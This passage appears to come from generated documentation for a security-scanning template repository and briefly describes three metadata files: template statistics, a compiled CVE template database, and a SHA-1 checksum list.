*   **TEMPLATES-STATS.json/md**: Automatically generated files providing a breakdown of templates by tag, author, directory, and severity [TEMPLATES-STATS.md:1-20]().
*   **cves.json**: A compiled database of all CVE-related templates, used for external integrations and tracking coverage [cves.json:1-10]().
*   **templates-checksum.txt**: A list of SHA-1 hashes for every file in the repository to maintain the integrity of the template library [templates-checksum.txt:1-10]().

**Sources:** [TEMPLATES-STATS.json:1-1](), [cves.json:1-20](), [templates-checksum.txt:1-15]()